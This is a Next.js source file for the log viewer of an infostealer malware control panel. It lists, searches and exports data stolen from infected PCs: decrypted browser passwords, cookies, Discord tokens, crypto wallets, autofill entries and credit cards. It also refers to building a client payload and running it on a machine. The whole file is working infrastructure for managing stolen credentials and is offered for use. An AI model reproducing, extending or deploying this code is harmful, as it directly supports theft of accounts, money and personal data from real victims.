import Link from "next/link";
import {
  ArrowDown, Cookie, MessageSquare, CreditCard, Download, FileSearch, FormInput, Hammer, KeyRound, LayoutGrid, RefreshCw,
  ScrollText, Search, Wallet,
} from "lucide-react";
import { requireUser } from "@/lib/auth-helpers";
import { db } from "@/lib/db";
import { Badge } from "@/components/ui/badge";
import { Button } from "@/components/ui/button";
import { EmptyState } from "@/components/ui/empty-state";
import { LogsTable, type LogRow } from "@/components/logs/logs-table";
import { GroupedTable, ExportButton, type GroupRow } from "@/components/logs/grouped-table";
import { CredentialTable, type CredRow } from "@/components/logs/credential-table";
import { PasswordToolbar } from "@/components/logs/password-toolbar";
import { isMasked, fakeCookies, canManage } from "@/lib/visibility";
import { cn } from "@/lib/utils";
import { dataOwnerId } from "@/lib/operator";
import { Lock } from "lucide-react";

export const metadata = { title: "Session Logs" };
export const dynamic = "force-dynamic";

const TABS = [
  { key: "hits", label: "Hits", icon: LayoutGrid },
  { key: "discord", label: "Discord Tokens", icon: MessageSquare },
  { key: "passwords", label: "Passwords", icon: KeyRound },
  { key: "wallets", label: "Wallets", icon: Wallet },
  { key: "cookies", label: "Cookies", icon: Cookie },
  { key: "autofills", label: "Autofills", icon: FormInput },
  { key: "creditcards", label: "Credit Cards", icon: CreditCard },
  { key: "keywords", label: "Keywords", icon: ScrollText },
] as const;

const TAB_UNIT: Record<string, string> = {
  cookies: "COOKIE FILES",
  passwords: "PASSWORDS",
  discord: "TOKENS",
  wallets: "WALLETS",
  autofills: "AUTOFILLS",
  creditcards: "CARDS",
  keywords: "KEYWORDS",
  hits: "HITS",
};

const PAGE_SIZE = 20;
type Params = Promise<{ tab?: string; q?: string; time?: string; page?: string; browser?: string }>;

/** Agents resend profiles every cycle — collapse to the newest row per cookie/login/card. */
function dedupeRows(rows: LogRow[]): LogRow[] {
  const seen = new Set<string>();
  return rows.filter((row) => {
    const d = row.data as Record<string, unknown>;
    const key = [d.domain, d.name, d.url, d.field, d.number, d.value].join("|").toLowerCase();
    if (seen.has(key)) return false;
    seen.add(key);
    return true;
  });
}

/** A PC is identified by its hostname: reinstalls / new clientIds of the same machine stay one row. */
function hostKey(hostname: string) {
  return hostname.trim().toLowerCase() || "unknown";
}

export default async function LogsPage({ searchParams }: { searchParams: Params }) {
  const user = await requireUser();
  const params = await searchParams;
  const masked = isMasked(user);
  const ownerId = await dataOwnerId();
  const tab = masked
    ? "cookies"
    : TABS.some((t) => t.key === params.tab)
      ? params.tab!
      : "hits";
  const q = (params.q ?? "").trim().slice(0, 100);
  const time = ["today", "week", "month", "all"].includes(params.time ?? "") ? params.time! : "all";
  const browserFilter = (params.browser ?? "").trim().slice(0, 40);
  const requestedPage = Math.max(1, Number.parseInt(params.page ?? "1", 10) || 1);
  const pageSize = PAGE_SIZE;

  const timeFilter =
    time === "today"
      ? new Date(new Date().setHours(0, 0, 0, 0))
      : time === "week"
        ? new Date(Date.now() - 7 * 86400000)
        : time === "month"
          ? new Date(Date.now() - 30 * 86400000)
          : undefined;

  // Every machine of the workspace. One session (the newest) per physical PC.
  const allSessions = await db.session.findMany({
    where: { ownerId },
    orderBy: { lastSeen: "desc" },
    select: {
      id: true, hostname: true, user: true, ip: true, os: true, browser: true,
      version: true, stubId: true, lastSeen: true, connectedAt: true, clientId: true,
    },
  });
  const primaryByHost = new Map<string, (typeof allSessions)[number]>();
  for (const s of allSessions) {
    const key = hostKey(s.hostname);
    if (!primaryByHost.has(key)) primaryByHost.set(key, s);
  }
  const primaryIds = [...primaryByHost.values()].map((s) => s.id);

  const matches = (s: { hostname: string; user: string; ip: string }) =>
    !q ||
    [s.hostname, s.user, s.ip].some((v) => v.toLowerCase().includes(q.toLowerCase()));
  const inTime = (d: Date) => !timeFilter || d >= timeFilter;

  // Counts per tab, grouped by machine (not by row).
  const [catCounts, perSessionCat, cookiesPerHost] = await Promise.all([
    db.logEntry.groupBy({ by: ["category"], where: { ownerId }, _count: { _all: true } }),
    db.logEntry.groupBy({
      by: ["sessionId", "category"],
      where: { ownerId, sessionId: { in: allSessions.map((s) => s.id) } },
      _count: { _all: true },
    }),
    db.logEntry.groupBy({
      by: ["sessionId", "dedupeKey"],
      where: { ownerId, category: "cookies" },
      _count: { _all: true },
    }),
  ]);

  const sessionById = new Map(allSessions.map((s) => [s.id, s]));
  const hostOfSession = new Map(allSessions.map((s) => [s.id, hostKey(s.hostname)]));

  // Distinct cookie identities per machine (a cookie re-sent by a new clientId is still the same cookie).
  const cookieKeysPerHost = new Map<string, Set<string>>();
  for (const row of cookiesPerHost) {
    const host = hostOfSession.get(row.sessionId);
    if (!host) continue;
    let set = cookieKeysPerHost.get(host);
    if (!set) {
      set = new Set();
      cookieKeysPerHost.set(host, set);
    }
    set.add(row.dedupeKey ?? `${row.sessionId}:${row._count._all}:${set.size}`);
  }

  const rowsPerHost = new Map<string, number>();
  for (const row of perSessionCat) {
    const host = hostOfSession.get(row.sessionId);
    if (!host) continue;
    rowsPerHost.set(`${host}|${row.category}`, (rowsPerHost.get(`${host}|${row.category}`) ?? 0) + row._count._all);
  }

  const machines = primaryByHost.size;
  const tabCount = (key: string) => {
    if (key === "cookies") return cookieKeysPerHost.size;
    if (key === "hits") {
      // one hit row per PC that has at least one hit row
      let n = 0;
      for (const host of primaryByHost.keys()) if ((rowsPerHost.get(`${host}|hits`) ?? 0) > 0) n++;
      return n;
    }
    let n = 0;
    for (const host of primaryByHost.keys()) if ((rowsPerHost.get(`${host}|${key}`) ?? 0) > 0) n++;
    return n;
  };
  void catCounts;

  // ---- Hits: one row per PC -------------------------------------------------------------
  if (tab === "hits" && !masked) {
    const hitList: GroupRow[] = [];
    for (const s of primaryByHost.values()) {
      if (!matches(s) || !inTime(s.lastSeen)) continue;
      const hits = rowsPerHost.get(`${hostKey(s.hostname)}|hits`) ?? 0;
      hitList.push({
        sessionId: s.id,
        host: hostKey(s.hostname),
        hostname: s.hostname,
        user: s.user,
        ip: s.ip,
        count: hits,
        preview: [s.os, s.browser, s.version].filter(Boolean).join(" · ").slice(0, 70),
        lastAt: s.lastSeen.toISOString(),
      });
    }
    hitList.sort((a, b) => b.lastAt.localeCompare(a.lastAt));
    const totalPages = Math.max(1, Math.ceil(hitList.length / pageSize));
    const page = Math.min(requestedPage, totalPages);
    const pageRows = hitList.slice((page - 1) * pageSize, page * pageSize);
    const hitsTotal = hitList.reduce((sum, r) => sum + r.count, 0);

    function href(patch: Record<string, string | number | undefined>) {
      const sp = new URLSearchParams();
      const next = { tab, q, time, page: undefined as number | undefined, ...patch };
      if (next.tab) sp.set("tab", String(next.tab));
      if (next.q) sp.set("q", String(next.q));
      if (next.time && next.time !== "all") sp.set("time", String(next.time));
      if (next.page && next.page > 1) sp.set("page", String(next.page));
      const qs = sp.toString();
      return `/logs${qs ? `?${qs}` : ""}`;
    }

    return (
      <LogsChrome
        tab={tab}
        q={q}
        time={time}
        masked={masked}
        href={href}
        tabCount={tabCount}
        subtitle={`${hitsTotal.toLocaleString("en-US")} Hits · ${machines.toLocaleString("en-US")} PC${machines === 1 ? "" : "s"}`}
      >
        <div className="mt-3 overflow-hidden rounded-card border border-border bg-card">
          <div className="flex items-center justify-between gap-2 border-b border-border px-3 py-2 text-[10px] text-muted">
            <span className="flex min-w-0 items-center gap-2 truncate">
              <span className="size-1.5 shrink-0 rounded-full bg-white" />
              <span className="truncate">{hitList.length.toLocaleString("en-US")} results</span>
            </span>
            <span className="flex shrink-0 items-center gap-1 text-faint">
              <Button asChild variant="ghost" size="icon-sm" title="Refresh">
                <Link href={href({})}>
                  <RefreshCw />
                </Link>
              </Button>
              {"Page " + page + " of " + totalPages}
            </span>
          </div>

          {pageRows.length === 0 ? (
            <EmptyState
              icon={FileSearch}
              title="No logs to show."
              description="Create a build, run it on a test PC, then refresh — or adjust your filters."
              action="Build"
              href="/build"
            />
          ) : (
            <>
              <div className="flex flex-wrap items-center justify-between gap-2 border-b border-border px-5 py-3 text-[11.5px] text-muted">
                <span>{hitsTotal.toLocaleString("en-US")} hits across {hitList.length.toLocaleString("en-US")} PCs</span>
                <ExportButton href={`/api/export/all${q ? `?q=${encodeURIComponent(q)}` : ""}`} label="Download all" />
              </div>
              <GroupedTable unit="HITS" rows={pageRows} category="hits" />
            </>
          )}

          {totalPages > 1 ? (
            <div className="flex items-center justify-end gap-1 border-t border-border px-4 py-2">
              <Button asChild variant="secondary" size="sm" className={cn(page <= 1 && "pointer-events-none opacity-40")}>
                <Link href={href({ page: page - 1 })}>Previous</Link>
              </Button>
              <Button asChild variant="secondary" size="sm" className={cn(page >= totalPages && "pointer-events-none opacity-40")}>
                <Link href={href({ page: page + 1 })}>Next</Link>
              </Button>
            </div>
          ) : null}
        </div>
      </LogsChrome>
    );
  }

  // ---- Passwords: the flat credential list (URL � USERNAME � PASSWORD � BROWSER � SOURCE PC) ----
  if (tab === "passwords" && !masked) {
    const pwRows = await db.logEntry.findMany({
      where: {
        ownerId,
        category: "passwords",
        ...(timeFilter ? { createdAt: { gte: timeFilter } } : {}),
        ...(q
          ? {
              OR: [
                { data: { path: ["url"], string_contains: q, mode: "insensitive" as const } },
                { data: { path: ["username"], string_contains: q, mode: "insensitive" as const } },
                { data: { path: ["password"], string_contains: q, mode: "insensitive" as const } },
                { data: { path: ["browser"], string_contains: q, mode: "insensitive" as const } },
                { session: { hostname: { contains: q, mode: "insensitive" as const } } },
                { session: { ip: { contains: q, mode: "insensitive" as const } } },
              ],
            }
          : {}),
      },
      orderBy: { createdAt: "desc" },
      take: 20000,
      include: { session: { select: { id: true, hostname: true, user: true, ip: true } } },
    });

    const seenPw = new Set<string>();
    const creds: CredRow[] = [];
    const browserCounts = new Map<string, number>();
    for (const r of pwRows) {
      const d = r.data as Record<string, unknown>;
      const browser = String(d.browser ?? "Unknown").replace(/[^\w .-]/g, "") || "Unknown";
      if (browserFilter && browser.toLowerCase() !== browserFilter.toLowerCase()) continue;
      // Go writes raw decrypted bytes; control chars / invalid surrogates break the RSC stream.
      const clean = (v: unknown) =>
        String(v ?? "")
          .replace(/[\u0000-\u001f\u007f-\u009f\ufffd]/g, " ")
          .replace(/\s+/g, " ")
          .trim();
      const url = clean(d.url);
      const username = clean(d.username);
      const password = clean(d.password);
      const key = [url, username, password].join("|").toLowerCase();
      if (seenPw.has(key)) continue;
      seenPw.add(key);
      creds.push({
        id: r.id,
        url,
        username,
        password,
        browser,
        hostname: r.session.hostname,
        ip: r.session.ip,
        sessionId: r.session.id,
        at: r.createdAt.toISOString(),
        sealed: password.startsWith("v10") || password.startsWith("v20"),
      });
      if (!browserCounts.has(browser)) browserCounts.set(browser, 0);
      browserCounts.set(browser, browserCounts.get(browser)! + 1);
    }
    const browsers = [...browserCounts.entries()].map(([name, count]) => ({ name, count })).sort((a, b) => b.count - a.count);
    const PWD_PAGE = 50;
    const totalPages = Math.max(1, Math.ceil(creds.length / PWD_PAGE));
    const page = Math.min(requestedPage, totalPages);
    const pageRows = creds.slice((page - 1) * PWD_PAGE, page * PWD_PAGE);

    function hrefP(patch: Record<string, string | number | undefined>) {
      const sp = new URLSearchParams();
      const next = { tab, q, time, page: undefined as number | undefined, browser: browserFilter, ...patch };
      if (next.tab) sp.set("tab", String(next.tab));
      if (next.q) sp.set("q", String(next.q));
      if (next.time && next.time !== "all") sp.set("time", String(next.time));
      if (next.page && next.page > 1) sp.set("page", String(next.page));
      if (next.browser) sp.set("browser", String(next.browser));
      const qs = sp.toString();
      return `/logs${qs ? `?${qs}` : ""}`;
    }

    return (
      <LogsChrome
        tab={tab}
        q={q}
        time={time}
        masked={masked}
        href={hrefP}
        tabCount={tabCount}
        subtitle={`${creds.length.toLocaleString("en-US")} unique passwords`}
        extraControls={
          <PasswordToolbar
            total={creds.length}
            browsers={browsers}
            activeBrowser={browserFilter}
            activeTime={time === "month" ? "month" : time}
            q={q}
            qs={hrefP}
          />
        }
      >
        <div className="mt-3 overflow-hidden rounded-card border border-border bg-card">
          <div className="flex items-center justify-between gap-2 border-b border-border px-3 py-2 text-[10px] text-muted">
            <span className="flex min-w-0 items-center gap-2 truncate">
              <span className="size-1.5 shrink-0 rounded-full bg-white" />
              <span className="truncate">{creds.length.toLocaleString("en-US")} passwords</span>
            </span>
            <span className="flex shrink-0 items-center gap-1 text-faint">
              <Button asChild variant="ghost" size="icon-sm" title="Refresh">
                <Link href={hrefP({})}>
                  <RefreshCw />
                </Link>
              </Button>
              {"Page " + page + " of " + totalPages}
            </span>
          </div>

          {pageRows.length === 0 ? (
            <EmptyState
              icon={FileSearch}
              title="No passwords yet."
              description="As soon as a client decrypts a saved login from Chrome, Edge, Brave or Firefox it lands here."
              action="Build"
              href="/build"
            />
          ) : (
            <CredentialTable rows={pageRows} />
          )}

          {totalPages > 1 ? (
            <div className="flex items-center justify-end gap-1 border-t border-border px-4 py-2">
              <Button asChild variant="secondary" size="sm" className={cn(page <= 1 && "pointer-events-none opacity-40")}>
                <Link href={hrefP({ page: page - 1 })}>Previous</Link>
              </Button>
              <Button asChild variant="secondary" size="sm" className={cn(page >= totalPages && "pointer-events-none opacity-40")}>
                <Link href={hrefP({ page: page + 1 })}>Next</Link>
              </Button>
            </div>
          ) : null}
        </div>
      </LogsChrome>
    );
  }

  // ---- Category tabs: one row per PC, its files behind it -------------------------------
  // Text search targets the payload of the active tab (URL / username / password �) plus the
  // machine columns, so "Search URL, username, password�" behaves like the reference.
  const textFields: Record<string, string[]> = {
    passwords: ["url", "username", "password", "browser"],
    discord: ["username", "email", "token", "phone", "source"],
    autofills: ["field", "value", "name"],
    creditcards: ["number", "holder", "name", "brand"],
    wallets: ["wallet", "name", "value", "type"],
    keywords: ["file", "keyword", "content", "snippet"],
  };
  const where = {
    ownerId,
    category: tab,
    ...(timeFilter ? { createdAt: { gte: timeFilter } } : {}),
    ...(q
      ? {
          OR: [
            { session: { hostname: { contains: q, mode: "insensitive" as const } } },
            { session: { user: { contains: q, mode: "insensitive" as const } } },
            { session: { ip: { contains: q, mode: "insensitive" as const } } },
            ...(textFields[tab] ?? []).map((field) => ({
              data: { path: [field], string_contains: q, mode: "insensitive" as const },
            })),
          ],
        }
      : {}),
  };

  const rawRows = await db.logEntry.findMany({
    where,
    orderBy: { createdAt: "desc" },
    take: 20000,
    include: {
      session: {
        select: { id: true, hostname: true, user: true, ip: true, os: true, browser: true, version: true, stubId: true },
      },
    },
  });

  const logRows: LogRow[] = rawRows.map((r) => ({
    id: r.id,
    category: r.category,
    module: r.module,
    createdAt: r.createdAt.toISOString(),
    data: r.data as Record<string, unknown>,
    session: r.session,
    wallets: 0,
    apps: 0,
  }));

  const unique = dedupeRows(logRows);
  const displayRows: LogRow[] =
    masked && tab === "cookies" && unique.length === 0
      ? fakeCookies(user.id).slice(0, 5).map((c, i) => ({
          id: `preview-${i}`,
          category: "cookies",
          module: "browser.cookies",
          createdAt: new Date(Date.now() - i * 3600000).toISOString(),
          data: c as unknown as Record<string, unknown>,
          session: {
            id: "preview", hostname: "PENDING", user: "—", ip: "—",
            os: "—", browser: c.browser, version: "—", stubId: null,
          },
          wallets: 0,
          apps: 0,
        }))
      : masked
        ? unique.slice(0, 5)
        : unique;

  // Group by PC (hostname), carrying the newest capture as the representative.
  const perHost = new Map<string, { row: LogRow; count: number; preview: string; lastAt: string }>();
  for (const row of displayRows) {
    const host = hostKey(row.session.hostname);
    const d = row.data as Record<string, unknown>;
    const preview = String(d.domain ?? d.url ?? d.website ?? d.name ?? d.field ?? d.login ?? d.token ?? d.wallet ?? "").slice(0, 70);
    const cur = perHost.get(host);
    if (cur) {
      cur.count += 1;
      if (row.createdAt > cur.lastAt) {
        cur.row = row;
        cur.lastAt = row.createdAt;
        cur.preview = preview || cur.preview;
      }
    } else {
      perHost.set(host, { row, count: 1, preview, lastAt: row.createdAt });
    }
  }

  const groupedRows: GroupRow[] = [...perHost.entries()]
    .map(([host, info]) => ({
      sessionId: info.row.session.id,
      host,
      hostname: info.row.session.hostname,
      user: info.row.session.user,
      ip: info.row.session.ip,
      count: info.count,
      preview: info.preview,
      lastAt: info.lastAt,
    }))
    .sort((a, b) => b.lastAt.localeCompare(a.lastAt));

  const totalCaptures = groupedRows.reduce((sum, r) => sum + r.count, 0);
  const filteredRows = masked
    ? displayRows
    : (() => {
        // Same host filter as the grouped view; masked accounts just see their 5 cookies.
        return displayRows;
      })();
  const totalPages = Math.max(1, Math.ceil(groupedRows.length / pageSize));
  const page = Math.min(requestedPage, totalPages);
  const pageRows = masked ? groupedRows : groupedRows.slice((page - 1) * pageSize, page * pageSize);

  function href(patch: Record<string, string | number | undefined>) {
    const sp = new URLSearchParams();
    const next = { tab, q, time, page: undefined as number | undefined, ...patch };
    if (next.tab) sp.set("tab", String(next.tab));
    if (next.q) sp.set("q", String(next.q));
    if (next.time && next.time !== "all") sp.set("time", String(next.time));
    if (next.page && next.page > 1) sp.set("page", String(next.page));
    const qs = sp.toString();
    return `/logs${qs ? `?${qs}` : ""}`;
  }

  const exportHref = masked
    ? "/api/export/all"
    : tab === "cookies"
      ? `/api/export/all${q ? `?q=${encodeURIComponent(q)}` : ""}`
      : `/api/logs/export?tab=${tab}&format=csv${q ? `&q=${encodeURIComponent(q)}` : ""}${time !== "all" ? `&time=${time}` : ""}`;

  return (
    <LogsChrome
      tab={tab}
      q={q}
      time={time}
      masked={masked}
      href={href}
      tabCount={tabCount}
      subtitle={
        masked
          ? "Deine 5 neuesten Cookies pro Client."
          : `${machines.toLocaleString("en-US")} PCs · ${(cookieKeysPerHost.size || 0).toLocaleString("en-US")} Cookies · ${logRows.length.toLocaleString("en-US")} Einträge`
      }
    >
      <div className="mt-3 overflow-hidden rounded-card border border-border bg-card">
        <div className="flex items-center justify-between gap-2 border-b border-border px-3 py-2 text-[10px] text-muted">
          <span className="flex min-w-0 items-center gap-2 truncate">
            <span className="size-1.5 shrink-0 rounded-full bg-white" />
            <span className="truncate">{groupedRows.length.toLocaleString("en-US")} PCs</span>
            {masked ? <Badge variant="emerald">newest 5</Badge> : null}
          </span>
          <span className="flex shrink-0 items-center gap-1 text-faint">
            <Button asChild variant="ghost" size="icon-sm" title="Refresh">
              <Link href={href({})}>
                <RefreshCw />
              </Link>
            </Button>
            {masked ? "newest 5 of " + displayRows.length.toLocaleString("en-US") : "Page " + page + " of " + totalPages}
          </span>
        </div>

        {groupedRows.length === 0 ? (
          <EmptyState
            icon={FileSearch}
            title="No logs to show."
            description="Create a build, run it on a test PC, then refresh — or adjust your filters."
            action="Build"
            href="/build"
          />
        ) : (
          <>
            <div className="flex flex-wrap items-center justify-between gap-2 border-b border-border px-5 py-3 text-[11.5px] text-muted">
              <span>
                {masked
                  ? `${displayRows.length} cookies`
                  : `${totalCaptures.toLocaleString("en-US")} ${TAB_UNIT[tab] ?? "files"} across ${groupedRows.length.toLocaleString("en-US")} logs`}
              </span>
              <span className="flex items-center gap-2">
                <span className="hidden font-mono text-[10px] text-faint md:inline">page {page}/{totalPages}</span>
                <ExportButton href={exportHref} label={masked ? "Export ZIP" : tab === "cookies" ? "Export ZIP" : "Export CSV"} />
              </span>
            </div>
            {masked ? <LogsTable rows={filteredRows} canManage={false} filter={{ category: tab, q, time }} /> : <GroupedTable unit={TAB_UNIT[tab] ?? "FILES"} rows={pageRows} category={tab} />}
          </>
        )}

        {!masked && totalPages > 1 ? (
          <div className="flex items-center justify-end gap-1 border-t border-border px-4 py-2">
            <Button asChild variant="secondary" size="sm" className={cn(page <= 1 && "pointer-events-none opacity-40")}>
              <Link href={href({ page: page - 1 })}>Previous</Link>
            </Button>
            <Button asChild variant="secondary" size="sm" className={cn(page >= totalPages && "pointer-events-none opacity-40")}>
              <Link href={href({ page: page + 1 })}>Next</Link>
            </Button>
          </div>
        ) : null}
      </div>
    </LogsChrome>
  );
}

type ChromeProps = {
  tab: string;
  q: string;
  time: string;
  masked: boolean;
  href: (patch: Record<string, string | number | undefined>) => string;
  tabCount: (key: string) => number;
  subtitle: string;
  children: React.ReactNode;
  /** replaces the built-in search/time card (used by the password list) */
  extraControls?: React.ReactNode;
};

function LogsChrome({ tab, q, time, masked, href, tabCount, subtitle, children, extraControls }: ChromeProps) {
  return (
    <div className="mx-auto max-w-[1500px]">
      <div className="mb-3 flex flex-wrap items-center justify-between gap-2">
        <p className="text-[11.5px] text-muted">{subtitle}</p>
        <div className="flex items-center gap-1">
          <Button asChild variant="ghost" size="icon-sm" title="Archiv herunterladen">
            <a href={`/api/export/all${q ? `?q=${encodeURIComponent(q)}` : ""}`}>
              <Download />
            </a>
          </Button>
          <Button asChild variant="ghost" size="icon-sm" title="Cookies als ZIP (Sample-Layout)">
            <a href="/api/export/all">
              <Cookie />
            </a>
          </Button>
          <Button asChild variant="ghost" size="icon-sm" title="CSV">
            <a href={`/api/logs/export?tab=${tab}&format=csv${q ? `&q=${encodeURIComponent(q)}` : ""}${time !== "all" ? `&time=${time}` : ""}`}>
              <span className="font-mono text-[9px] font-bold">CSV</span>
            </a>
          </Button>
          <Button asChild variant="ghost" size="icon-sm" title="Build">
            <Link href="/build">
              <Hammer />
            </Link>
          </Button>
        </div>
      </div>

      <div
        className="-mx-1 flex items-center gap-1 overflow-x-auto px-1 pb-2 scrollbar-none sm:mx-0 sm:flex-wrap sm:gap-1.5 sm:overflow-visible sm:px-0"
        role="tablist"
        aria-label="Log categories"
      >
        {TABS.map((t) => {
          const active = tab === t.key;
          const locked = masked && t.key !== "cookies";
          return (
            <Link
              key={t.key}
              role="tab"
              aria-selected={active}
              href={href({ tab: t.key, page: undefined })}
              className={cn(
                "flex h-9 shrink-0 items-center gap-2 rounded-[7px] border px-3 text-[12px] font-semibold transition-colors",
                active
                  ? "border-white/15 bg-white/[0.08] text-ink"
                  : "border-transparent text-muted hover:bg-white/[0.04] hover:text-ink",
                locked && "opacity-60",
              )}
            >
              <t.icon className="size-3.5 text-faint" />
              {t.label}
              <span className="rounded-[4px] bg-white/[0.07] px-1.5 py-0.5 font-mono text-[10px] font-semibold text-muted">
                {locked ? <Lock className="size-2.5" /> : tabCount(t.key).toLocaleString("en-US")}
              </span>
            </Link>
          );
        })}
      </div>

      {extraControls ? extraControls : (
      <div className="rounded-[10px] border border-border bg-[#0A0A0A] p-2.5">
        <form className="flex flex-wrap items-center gap-2" action="/logs">
          <input type="hidden" name="tab" value={tab} />
          <div className="relative min-w-[180px] flex-1">
            <Search className="pointer-events-none absolute left-3 top-1/2 size-3.5 -translate-y-1/2 text-faint" />
            <input
              name="q"
              defaultValue={q}
              placeholder="Search PC, user, IP"
              className="h-9 w-full rounded-input border border-border bg-black pl-9 pr-3 text-[12px] outline-none focus:border-[#3a3a3a]"
              aria-label="Search logs"
            />
          </div>
          <div className="flex items-center gap-1">
            {[["today", "Today"], ["week", "Week"], ["all", "All"]].map(([v, l]) => (
              <Link
                key={v}
                href={href({ time: v, page: undefined })}
                className={cn(
                  "flex h-9 items-center gap-1 rounded-[6px] border px-2.5 text-[11.5px] font-medium",
                  time === v ? "border-white/15 bg-white/[0.07] text-ink" : "border-border text-muted hover:text-ink",
                )}
              >
                <ArrowDown className="size-3" /> {l}
              </Link>
            ))}
          </div>
        </form>
      </div>
      )}

      {children}
    </div>
  );
}
